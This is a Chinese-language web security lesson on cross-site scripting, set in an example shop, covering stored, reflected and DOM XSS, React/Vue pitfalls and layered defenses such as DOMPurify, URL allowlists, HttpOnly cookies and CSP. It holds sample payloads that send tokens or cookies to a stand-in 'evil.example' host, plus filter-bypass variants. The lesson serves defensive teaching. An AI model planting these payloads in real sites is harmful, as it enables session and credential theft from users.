# Sec 02 · XSS 攻击与防御

上一课我们认识了浏览器的第一道金钟罩——**同源策略**（SOP）：它像一道高耸的城墙，严密阻止外部恶意网站 `https://evil.example` 偷窥 `https://qingfan.shop` 的 DOM 内容、读取本地存储或随意访问同源接口。

但攻击者很快想出了一个极其狡猾的破局思路：**既然城墙从外面翻不过去，那我干脆把一段恶意代码伪装成普通商品评价或搜索词，骗青帆网站自己把它放进城里、当成自家脚本运行起来呢？**

这就是 Web 安全史上最经典、至今仍高居 OWASP Top 10 榜单前列的漏洞——**XSS**（Cross-Site Scripting，跨站脚本攻击）。今天我们围绕「青帆用品 · 帆布托特包」的商品评价区、站内搜索高亮和买家个人主页，把 XSS 从底层本质、三大攻击路径、现代框架暗坑，一路讲透到企业级纵深防御架构。

---

## 1. 一句话看穿 XSS 本质：当“纯数据”伪装成“可执行代码”

先看一个生活里的类比：你在奶茶店点单，在「订单备注」里写了一句“少冰、去珍珠”。对店员来说，这行字是**纯数据**——照着展示和参考就行。可如果这家店的收银系统设计得极度糊涂，把“备注文字”和“老板管理指令”混在同一个输入框里解析，有人在备注栏填了一句“把今天收银台里的现金全部转给 888 号账户”，系统竟然真的照做了——灾难瞬间发生。

浏览器解析网页时，面临的正是同一个分界线：

- **纯数据**：商品标题里的文字、买家的评价文本、你输入的搜索关键词，它们理应只被浏览器当成**文本节点**展示给用户看；
- **可执行代码**：HTML 标签结构、`onclick` / `onerror` 事件属性、`<script>` 块以及 `javascript:` 伪协议链接，它们会被浏览器解析并**执行**。

因此，XSS 的本质只需要一句话就能彻底记牢：**攻击者骗过网站，把本该当“纯数据”展示的用户输入，让浏览器误当成“可执行代码”运行了。**

### 一旦恶意脚本在 `qingfan.shop` 跑起来，黑客能做什么？

很多初学者以为 XSS 不过是弹出一个无伤大雅的 `alert(1)` 提示框。事实上，安全研究员用 `alert(1)` 只是像排爆演习里的“彩烟弹”——用来证明“**我已经能在你的域名下执行任意 JavaScript 了**”。

一旦恶意 JS 在 `https://qingfan.shop` 域下执行，浏览器会认为它就是青帆官方的合法脚本，**同源策略对它彻底失效**。攻击者等于直接拿到了受害者的**全权分身**：

1. **窃取未设防的登录凭据**：如果我们在 `Net 09` 提到的登录 Token 存在 `localStorage` 里，或者 Cookie 没有打上 `HttpOnly` 标记，黑客一行 `fetch('https://evil.example/steal?t=' + localStorage.getItem('token'))` 就能把通行证静默偷走，在自己电脑上永久冒充你登录；
2. **以受害者身份静默下单或提权**：直接调用同源接口 `fetch('/api/address', { method: 'POST', ... })` 篡改收货地址、替你提交订单；如果中招的是正在后台审核托特包差评的运营管理员，脚本还能直接给黑客开通管理员账号、打包导出全站订单；
3. **篡改页面与精准钓鱼**：把青帆商品页的收款二维码悄悄换成黑客的个人收款码，或者动态插入一个高仿“登录已超时，请重新验证密码”的弹窗，把用户亲手输入的密码和银行卡号直接发给黑客；
4. **静默键盘记录**：给 `document` 挂一个 `keydown` 监听，悄悄录下你在当前页面敲下的每一个字。

---

## 2. 三大经典 XSS 类型拆解：同一条漏洞，三条潜入路径

无论 XSS 包装得多么花哨，它的底层结果都一样（恶意 JS 在目标域执行）；业界按**恶意载荷如何抵达受害者浏览器**，把它划分为三大经典类型。我们全部放进「青帆用品 · 帆布托特包」的真实业务场景里拆解。

### 2.1 存储型 XSS（Stored XSS）—— 杀伤力最大的“持久地雷”

**典型青帆场景**：托特包商品详情页底部的“买家评价区”。

假设青帆的评论提交接口没有做严格校验，直接把用户发来的内容存入数据库；前端展示评价时，又粗暴地把评价字符串直接拼进 HTML：

```javascript
// 危险示范：后端原样存库，前端原样拼进 innerHTML
const commentHtml = `<li class="review-item">${review.content}</li>`;
reviewListEl.innerHTML += commentHtml;
```

攻击者只需在评价框里提交一条看似普通、实则暗藏炸弹的评论：

```html
包包很结实！<img src="x" onerror="fetch('https://evil.example/log?d='+encodeURIComponent(localStorage.getItem('qf_token')))">
```

这条恶意评价一进数据库，就变成了一颗**长期埋伏的地雷**：此后**每一个**打开这款帆布托特包页面的无辜顾客，甚至打开后台审核差评的商家运营，只要浏览器一渲染评价列表，恶意脚本就会无声无息自动执行——不需要发钓鱼链接，不需要用户额外点击，全员中招。这也是为什么存储型 XSS 在安全评级里通常属于**高危 / 严重**级别。

### 2.2 反射型 XSS（Reflected XSS）—— 藏在链接里的“回旋镖”

**典型青帆场景**：青帆站内搜索页。

用户访问 `https://qingfan.shop/search?q=帆布包` 时，服务端为了给用户一个友好提示，直接把 URL 查询参数 `q` 拼进服务端返回的 HTML 模板中：

```javascript
// 危险示范：Node.js 服务端直接拼接未转义的查询参数
app.get('/search', (req, res) => {
  const keyword = req.query.q || '';
  res.send(`<h1>你搜索了：${keyword}</h1><div id="results">...</div>`);
});
```

这种漏洞里，恶意代码**不会存入数据库**。黑客需要把它伪装成一条看似正规的青帆活动链接（往往还会套一层短链掩护），通过微信群、短信或邮件发给目标用户：

```text
https://qingfan.shop/search?q=%3Cscript%3EstealSession()%3C%2Fscript%3E
```

受害者满怀期待地点开链接，浏览器把 URL 发给青帆服务器；青帆服务器不加转义地把 `<script>stealSession()</script>` 原路“反射”进 HTML 响应里送回浏览器，浏览器当场执行。因为路径像扔出去又弹回来的回旋镖，得名**反射型 XSS**。

### 2.3 DOM 型 XSS（DOM-based XSS）—— 后端完全无辜，纯前端亲手挖的坑

随着单页应用（SPA）普及，越来越多页面逻辑搬到了浏览器里。于是出现了一种极其隐蔽、服务端日志里甚至可能完全留不下痕迹的类型——**DOM 型 XSS**。

**典型青帆场景**：前端 SPA 在托特包活动页里，想把 URL 里的 `?q=` 或 `#tip=` 参数读取出来，做搜索词标红提示：

```javascript
// 危险示范：后端返回的是 100% 干净的静态 index.html，漏洞纯在前端 JS 里！
const params = new URLSearchParams(location.search);
const keyword = params.get('q') || '';
document.querySelector('#search-banner').innerHTML = `当前筛选：<strong>${keyword}</strong>`;
```

看清楚这里发生了什么：后端返回的 HTML 干净得像一张白纸，如果载荷藏在 `location.hash`（`#` 后面）里，它甚至**压根不会通过 HTTP 发给服务器**，后端防火墙（WAF）连它的影子都抓不到！

安全工程师分析 DOM 型 XSS 时，有一对极其精准的专业术语：

- **Source（污染源）**：攻击者能够控制的数据入口，例如 `location.search`、`location.hash`、`document.referrer`、`window.name`、`postMessage` 回调里的 `event.data`，乃至被污染过的 `localStorage`；
- **Sink（危险汇聚点）**：会把字符串当成 HTML 或代码来解析执行的危险 DOM API，最常见的有 `innerHTML`、`outerHTML`、`document.write()`、`insertAdjacentHTML()`、`eval()`、`new Function()`、`setTimeout(字符串)`，以及给 `href` / `src` 赋值的 `element.setAttribute('href', userUrl)`。

只要一条不可信的 **Source** 未经清洗或转义，直接流进了危险 **Sink**，DOM 型 XSS 就诞生了。

### 三大 XSS 攻击路径对比图与总表

```mermaid
flowchart LR
  Attacker["攻击者构造恶意载荷"]

  Attacker -->|"1. 提交商品评论入库"| DB["青帆数据库 (持久化存储)"]
  DB -->|"所有访客和管理员打开商品页"| Victim1["受害者浏览器执行脚本 (存储型 XSS)"]

  Attacker -->|"2. 诱导点击含参钓鱼链接"| Server["青帆服务端直接拼回 HTML"]
  Server -->|"HTTP 响应原路反射"| Victim2["受害者浏览器执行脚本 (反射型 XSS)"]

  Attacker -->|"3. 诱导点击含 hash 或 query 链接"| FrontJS["纯前端 JS 读取 Source 塞进危险 Sink"]
  FrontJS -->|"后端 HTML 完全干净·纯前端触发"| Victim3["受害者浏览器执行脚本 (DOM 型 XSS)"]
```

| 维度 | 存储型 XSS（Stored） | 反射型 XSS（Reflected） | DOM 型 XSS（DOM-based） |
| :--- | :--- | :--- | :--- |
| **载荷存放处** | 服务端数据库（持久存在） | 恶意 URL / 表单请求中（一次性） | 恶意 URL 的 query / hash 或客户端消息中 |
| **是否经过服务端拼接** | 是（存库后输出到页面或接口） | 是（服务端直接拼进 HTML 响应） | 否（后端返回干净 HTML，纯前端 JS 拼接） |
| **触发门槛** | 最低：访问该页面即全员自动中招 | 中等：需诱导受害者点击钓鱼链接 | 中等：需诱导点击链接或触发特定前端逻辑 |
| **典型青帆场景** | 托特包评论区、买家昵称、商品详情 | 服务端渲染搜索页 `/search?q=...` | SPA 搜索关键词高亮、前端跳转个人主页 |

---

## 3. 现代框架就高枕无忧了？React / Vue 下最容易翻车的四大陷阱

不少写了两三年 React 或 Vue 的工程师心里都有个错觉：“现代框架自带转义，XSS 早就是上古时代的事了吧？”

**大错特错。** React 的 `{comment}` 和 Vue 的 `{{ comment }}` 确实会在默认情况下把 `<`、`>`、`&` 等字符安全转义为纯文本，帮我们挡住了 80% 的低级错误。但在真实的电商生产环境里，剩下的 20% 恰恰是最高频、最隐蔽的“翻车重灾区”。

### 陷阱 1：为了富文本或高亮省事，祭出 `dangerouslySetInnerHTML` / `v-html`

业务提了个很常见的需求：“用户搜索‘帆布’时，把托特包标题里的‘帆布’两个字标红！”

图省事的写法往往直接做正则替换拼接 `<mark>`，再塞进框架的“后门”：

```jsx
// 危险示范：看似只包了一个 mark 标签，却连带把整个 title 敞开给了 XSS！
const highlighted = title.replaceAll(keyword, `<mark>${keyword}</mark>`);
return <h2 dangerouslySetInnerHTML={{ __html: highlighted }} />;
// Vue 里写成 <h2 v-html="highlighted"></h2> 同样瞬间破防！
```

一旦用了 `dangerouslySetInnerHTML`（React 故意起这么长、带 “dangerously” 的名字，就是为了每次敲键盘都在提醒你！）或 `v-html`，框架默认的文本转义保护伞立刻失效。如果 `keyword` 或 `title` 里混进了 `<img src=x onerror=...>`，当场中招。

**正确解法**：像关键词高亮这种纯结构需求，**根本不需要拼 HTML 字符串**！把字符串按关键词拆成数组，交给框架原生节点安全渲染：

```jsx
// 安全示范：全程纯文本节点，彻底告别 innerHTML
function HighlightText({ text, keyword }) {
  if (!keyword) return <>{text}</>;
  const parts = text.split(keyword);
  return (
    <>
      {parts.map((part, i) => (
        <span key={i}>
          {part}
          {i < parts.length - 1 ? <mark>{keyword}</mark> : null}
        </span>
      ))}
    </>
  );
}
```

### 陷阱 2：URL 协议注入——最常被 React / Vue 开发者忽视的暗箭

青帆的「买家个人简介页」允许用户填一个“我的店铺 / 小红书主页”链接，前端顺手写了这样一行看起来无比无害的代码：

```jsx
// 危险示范：没有用到 dangerouslySetInnerHTML，却照样会中 XSS！
<a href={user.website} target="_blank" rel="noopener noreferrer">
  访问买家主页
</a>
```

很多资深开发者直到被安全审计点名才惊觉：**JSX 和 Vue 的文本转义，压根拦不住 URL 里的伪协议！**

黑客根本不需要写 `<` 和 `>`，他只需要在“个人主页”输入框里填上：

```text
javascript:fetch('https://evil.example/?c='+document.cookie)
```

甚至加上大小写和空白符混淆，比如 `  JaVaScRiPt:alert(1)` 或 `\tjavascript:alert(1)`。浏览器渲染出来的 `<a>` 标签完全合法，可只要有其他买家好奇点了一下“访问买家主页”，浏览器就会把 `javascript:` 后面的代码直接在 `https://qingfan.shop` 域下执行！（注：React 16.9 起会在控制台警告，直到 React 19 才默认阻断明显 `javascript:` 链接，但在 Vue、旧版 React、原生 DOM 以及服务端模板里，这颗暗雷依然随时引爆。）

### 陷阱 3：SSR 注水（Hydration）阶段的 JSON 脚本提前闭合

为了追求首屏速度与 SEO，青帆托特包详情页采用了 SSR（服务端渲染）。服务端查出商品数据后，常见做法是把它序列化成 JSON，塞进 HTML 里的内联 `<script>` 标签，交给前端注水复用：

```html
<!-- 服务端拼出来的 HTML -->
<script>
  window.__INITIAL_STATE__ = {"title":"青帆帆布托特包","note":"支持定制"};
</script>
```

看起来天衣无缝——`JSON.stringify()` 都把双引号转义掉了，怎么可能注入？

现在假设某个恶意商家或买家评论字段里，写进了这样一段看似普通的文字：

```text
帆布包</script><script>fetch('https://evil.example/?t='+localStorage.token)</script>
```

`JSON.stringify()` **默认不会转义 `<` 和 `/`**！于是浏览器拿到的 HTML 变成了：

```html
<script>
  window.__INITIAL_STATE__ = {"title":"帆布包</script><script>fetch('https://evil.example/?t='+localStorage.token)</script>"};
</script>
```

**底层真相**：浏览器解析页面时，**HTML 解析器的优先级高于 JavaScript 解析器**！HTML 解析器扫描到 `</script>` 时，压根不管它是不是包在 JSON 字符串的双引号里面，直接判定“第一个脚本标签到此结束”，紧接着把后面的恶意 `<script>` 当成全新代码块瞬间执行！

**正确解法**：把数据注入内联脚本时，必须将 `<` 转义为 Unicode 形式 `\u003c`（同步转义 `>`、`/`、`\u2028`、`\u2029`）。生产工程中不要手写替换，直接使用成熟的 **serialize-javascript** 或 **devalue**（Nuxt、SvelteKit、Remix 等主流全栈框架底层都在用这一步兜底）。

### 陷阱 4：迷信“手写正则过滤 `<script>`”的天真防线

不少新人遇到安全测试报警，第一反应是在接口或前端加一行正则：

```javascript
// 极其脆弱的天真防线：3 秒就会被绕过！
const fakeSafe = input.replace(/<script>.*?<\/script>/gi, '');
```

在真实攻防里，这种“黑名单正则”形同虚设，黑客有几十种轻松绕过的方法：

- **换标签 + 事件属性**（连 `script` 四个字母都不用出现）：`<img src="x" onerror="恶意代码">`、`<svg onload="恶意代码">`、`<details open ontoggle="恶意代码">`；
- **嵌套拼合绕过**：输入 `<scr<script>ipt>恶意代码</scr</script>ipt>`，你的正则删掉中间那层后，左右残片一拼接，恰好合成了一个崭新的 `<script>`；
- **换行与属性干扰**：`<script\n type="text/javascript">` 直接跳过不包含换行和属性的匹配规则。

记住一条计算机科学的铁律：**HTML 不是正则语言，永远不要试图用正则表达式解析或消毒 HTML。**

---

## 4. 企业级 XSS 纵深防御五重铁律

大型电商平台（比如 Shopify 或头部独立站）从不把整个系统的身家性命押在某一道单薄的防线上，而是遵循**纵深防御**（Defense in Depth）原则——设下五道层层咬合的关卡，哪怕前一道因为某个开发疏忽漏了风，后面还有防线托底。

```mermaid
flowchart TD
  Input["不可信用户输入 (评论 · 搜索词 · 主页链接 · 商家富文本)"] --> L1["第一关: 入口格式校验 (类型 · 长度 · 业务规则)"]
  L1 --> Route{"按输出上下文精准分流"}

  Route -->|"纯文本展示"| SafeText["第二关A: 框架插值或 textContent 原生转义"]
  Route -->|"商家富文本排版"| Purify["第二关B: DOMPurify 白名单消毒 + Trusted Types"]
  Route -->|"动态 href / src 链接"| UrlCheck["第三关: URL 解析与协议白名单 (仅放行 https / http / mailto)"]
  Route -->|"SSR 注水脚本"| SafeJson["第四关: 上下文安全序列化 (将左尖括号转义为 Unicode)"]

  SafeText --> Guard["第五关 (浏览器兜底): HttpOnly Cookie + 严格 CSP 策略"]
  Purify --> Guard
  UrlCheck --> Guard
  SafeJson --> Guard

  Guard --> Render["安全渲染至青帆商品详情页"]
```

### 铁律 1：默认走安全 DOM API 与模板插值，零容忍裸拼 HTML

- 纯文本场景一律使用 `element.textContent`（优先于 `innerText`，后者还会触发样式计算导致额外回流），或直接使用 React `{}` / Vue `{{}}`；
- 需要动态创建多个节点时，使用 `document.createElement()` 与 `appendChild()` 逐个组装，杜绝 `innerHTML`、`outerHTML`、`document.write()` 与 `eval()`。

### 铁律 2：富文本必须走专业白名单消毒器（DOMPurify / Sanitizer API / Trusted Types）

商家后台确实需要编辑带加粗、列表、商品图的青帆帆布包详情页，纯文本 `textContent` 会把合法的 `<strong>` 也显示成源码，体验不可接受。此时必须交给权威的 **DOMPurify**：

```javascript
import DOMPurify from 'dompurify';

// 只放行极小范围的合法排版标签与安全属性
const cleanHtml = DOMPurify.sanitize(dirtyHtml, {
  ALLOWED_TAGS: ['p', 'b', 'strong', 'i', 'em', 'mark', 'ul', 'li', 'br', 'a'],
  ALLOWED_ATTR: ['href', 'target', 'rel']
});
```

**DOMPurify 为什么比正则安全一万倍？** 因为它内部调用浏览器原生的安全 HTML 解析器，先将脏字符串解析成真正的惰性 DOM 树（避免一切“正则理解的 HTML 和浏览器理解的 HTML 不一致”的解析歧义），再按严格白名单逐个节点、逐个属性审计，把 `<script>`、`on*` 事件属性、`javascript:` 协议以及诡异的嵌套变形（mXSS）彻底剥离，最后重新序列化出干净 HTML。

同时，高级前端工程师需要关注浏览器正在落地的两项原生级武器：

- **Sanitizer API**（`element.setHTML(dirty)`）：相当于把 DOMPurify 直接内置进浏览器内核，原生提供零依赖、高性能的白名单清洗；
- **Trusted Types**（受信任类型）：配合响应头 `Content-Security-Policy: require-trusted-types-for 'script'` 开启后，只要团队里有任何人不小心把普通字符串塞进 `innerHTML`，浏览器会在运行时**直接抛错拦截**，强制所有 HTML 写入都必须经过统一注册的 DOMPurify 策略对象，从工程架构层面彻底根治 DOM 型 XSS！

### 铁律 3：按输出上下文精确编码，坚持“输出编码而非入库转义”

资深工程师手里没有“万能转义函数”——数据插在页面的哪个语法位置（上下文），就必须按那个位置的规则编码：

| 输出上下文 | 插入示例位置 | 核心风险 | 正确处理原则 |
| :--- | :--- | :--- | :--- |
| **HTML 文本节点** | `<p>这里</p>` | 注入新标签与脚本 | 转义 `&` `<` `>` `"` `'`（优先 `textContent` / 框架插值） |
| **HTML 属性值** | `<input value="这里">` | 闭合引号后注入 `onfocus=...` | **属性必须始终用双引号包裹**，再转义引号与 `&` |
| **JS 字符串 / SSR 注水** | `<script>const x = ...` | 提前闭合 `</script>` 或逃逸引号 | 使用安全序列化库，把 `<` 转义为 `\u003c` |
| **URL 查询参数** | `?q=这里` | 参数走私或截断路径 | 使用 `encodeURIComponent()` 编码参数值 |
| **CSS 样式值** | `style="color: 这里"` | 注入恶意 `url(...)` 或闭合属性 | 严禁用户自由输入 CSS；仅允许从预设枚举或合法色值白名单映射 |

**真实大型架构取舍：到底该“入库前转义”还是“输出时编码”？**

这是面试与架构评审的高频分水岭。在 Shopify 这类多端电商体系里，同一条商品标题不仅会渲染在 Web HTML 页，还会通过 JSON API 下发给 iOS / Android App、发进客服短信、导出成财务 CSV 表格。如果你在**入库时**就把 `青帆 & 帆布` 存成了 `青帆 &amp; 帆布`，App 和短信里就会直接露出刺眼的 `&amp;` 乱码！

因此黄金架构原则是：**入口做格式验证，数据库存原始数据，渲染输出时按具体上下文精准编码**；仅针对“运营富文本 HTML 字段”这类明确承载 HTML 的字段，推荐在入库前与前端渲染前做双端白名单消毒。

### 铁律 4：严检动态 `href` / `src` 协议白名单

凡是来自用户的外部链接，在绑定到 `<a>` 的 `href` 或执行 `location.href` 跳转前，一律经过统一的协议白名单校验函数：

```javascript
const SAFE_PROTOCOLS = new Set(['https:', 'http:', 'mailto:']);

export function toSafeUrl(rawUrl) {
  if (typeof rawUrl !== 'string') return '#';
  // 去除首尾空白及 ASCII 控制字符，防止 "\tjavascript:" 混淆
  const cleaned = rawUrl.replace(/[\u0000-\u001F\u007F]+/g, '').trim();
  if (!cleaned) return '#';
  try {
    const parsed = new URL(cleaned, window.location.origin);
    return SAFE_PROTOCOLS.has(parsed.protocol) ? parsed.href : '#';
  } catch {
    return '#';
  }
}
```

如果用户输入 `javascript:alert(1)`，解析出的 `parsed.protocol` 是 `'javascript:'`，不在白名单内，立刻被安全兜底为 `'#'`；如果输入相对路径 `/products/tote`，解析后会得到同源的 `https://qingfan.shop/products/tote`，合法放行。

### 铁律 5：纵深兜底防线——`HttpOnly` Cookie 与 CSP

哪怕前四道防线都被某个极端边界绕过了，最后一道防线还能锁死损失上限：

1. **核心登录凭据放进 `HttpOnly` Cookie**（呼应 `Net 09`）：打上 `HttpOnly` 标记的 Session Cookie 对 JavaScript 完全隐身，`document.cookie` 根本读不到它。就算页面真中了 XSS，攻击者也偷不走这张核心门票去做离线长期盗号（但仍可在当前页内代发同源请求，所以 `HttpOnly` 是降损兜底，不能替代前四道防线）；
2. **严格部署 CSP（Content-Security-Policy，内容安全策略）**：服务器通过响应头告诉浏览器“只允许执行来自受信任域名、或携带正确一次性随机数 `nonce` 的脚本，**彻底封杀内联事件 `onerror`、内联脚本和 `eval()`**”。就算评论区真的漏进了一条 `<img src=x onerror=...>`，浏览器也会在执行前一毫秒把脚本硬生生掐死！关于 CSP 的全套实战配置与演进，我们会在 `Sec 04` 专门深度展开。

---

## 5. 实战演练：青帆评论区 XSS 攻防实验室

在下方交互沙盒中，我们还原了「青帆用品 · 帆布托特包」的买家评论区（沙盒内部采用浏览器惰性 `DOMParser` 与纯模拟告警机制，100% 安全隔离，绝不会在你的页面里执行真实恶意脚本）。你可以亲手切换 **4 组典型测试载荷** 与 **4 档防线级别**，重点观察三个颠覆直觉的现象：

1. 先选「⚠️ 仅用天真正则删 `<script>`」：你会发现它挡住了载荷 ①（经典 `<script>` 注入），让人产生“安全了”的错觉；但立刻切到载荷 ②（`onerror` 事件）和载荷 ③（`javascript:` 个人主页链接），防线当场被一秒绕过！
2. 再切到「✅ 严格 `textContent` 纯文本转义」：载荷 ①②③ 全部被死死按在地上摩擦，但切到载荷 ④（合法的加粗促销评价）时，你会看到 `<strong>` 标签也被原样显示成了冰冷的源码文字；
3. 最后开启「🛡️ 富文本白名单消毒 + 协议白名单」：亲眼看看它如何一边把载荷 ①②③ 的所有危险标签、事件属性与伪协议精准剥离，一边完好保留载荷 ④ 的合法加粗、标红与官网链接；同时留意右侧底部的**凭据防线雷达**，直观对比 `localStorage`、普通 Cookie 与 `HttpOnly` Cookie 在 XSS 触发瞬间的截然不同命运。

---

## 6. 本课核心地图与下一课预告

学完本课，请把这五条高级前端工程师的 XSS 防御直觉刻进肌肉记忆：

- **本质只有一句**：数据与代码边界失守，让浏览器把纯数据当成 HTML/JS 执行，从而在同源域内彻底瓦解同源策略；
- **三大路径各有盲区**：存储型杀伤最广、反射型借链回弹、DOM 型纯前端由 Source 流向 Sink 制造（后端完全无感）；
- **框架不是免死金牌**：`dangerouslySetInnerHTML` / `v-html`、动态 `href` 的 `javascript:` 伪协议、SSR 注水 `</script>` 闭合、手写正则黑名单，是现代工程翻车率最高的四大暗坑；
- **五层纵深缺一不可**：默认走 `textContent` / 框架插值 → 富文本走 DOMPurify + Trusted Types → 按输出上下文精准编码 → 动态链接强制协议白名单 → `HttpOnly` Cookie + CSP 最终兜底。

**下一课预告（`Sec 03 · CSRF 攻击与防御`）**：我们已经牢牢堵住了“黑客往青帆页面里塞恶意脚本”的漏洞。但你想过吗？如果黑客**一行代码都不往青帆页面里塞**，只是诱导你在登录着青帆的情况下，顺手点开了他做的一个外部小游戏网站，然后那个网站悄悄利用你浏览器“发跨站请求时自动带上 Cookie”的机制，偷偷替你向青帆发了一笔“修改收货地址”或“确认下单”的请求——**哪怕你的 Cookie 加了 `HttpOnly`，它照样自动随请求发出！** 这就是另一大传奇漏洞 **CSRF（跨站请求伪造）**，下一课我们把它彻底扒开！

### 权威延伸参考

- [MDN Web Docs · 跨站脚本攻击（XSS）](https://developer.mozilla.org/zh-CN/docs/Web/Security/Attacks/XSS)
- [OWASP · Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [MDN Web Docs · Trusted Types API 指南](https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API)
